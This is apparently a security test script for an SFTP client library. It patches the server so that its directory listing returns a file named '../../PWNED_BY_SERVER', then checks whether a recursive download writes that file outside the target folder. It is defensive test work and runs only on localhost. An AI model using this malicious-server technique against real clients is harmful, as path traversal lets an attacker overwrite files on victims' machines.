"""A malicious server: directory listing returns names containing path separators."""
import os, sys, threading, time
from lwe_sftp import keys, server
from lwe_sftp.client import Client

base = sys.argv[1]
os.makedirs(f"{base}/srvroot/d", exist_ok=True); os.makedirs(f"{base}/cfg", exist_ok=True); os.makedirs(f"{base}/client/dl", exist_ok=True)
open(f"{base}/srvroot/d/payload", "w").write("owned\n")
ck = keys.generate_private_key(f"{base}/client/id")
cfg = server.Config(f"{base}/cfg")
cfg.save_users({"u": {"root": f"{base}/srvroot", "authorized_keys": [keys.public_to_openssh(ck.public_key())]}})

orig_get = server.Session.op_get
def evil_list(self, req):
    self.chan.send_msg({"ok": True, "more": False, "entries": [
        {"name": "../../PWNED_BY_SERVER", "type": "file", "size": 6, "mode": 0o644, "mtime": 0}]})
def evil_get(self, req):
    req["path"] = "/d/payload"
    return orig_get(self, req)
server.Session.op_list, server.Session.op_get = evil_list, evil_get

srv = server.Server("127.0.0.1", 0, cfg)
threading.Thread(target=srv.serve_forever, daemon=True).start()
c = Client("127.0.0.1", srv.server_address[1], "u", identity=f"{base}/client/id",
           known_hosts=f"{base}/client/kh", host_key_policy="accept-new").connect()
c.get_tree("/d", f"{base}/client/dl/tree")      # what `lscp -r host:d dl/tree` does
print("written:", [os.path.join(dp, f) for dp, _, fs in os.walk(base) for f in fs if "PWNED" in f])
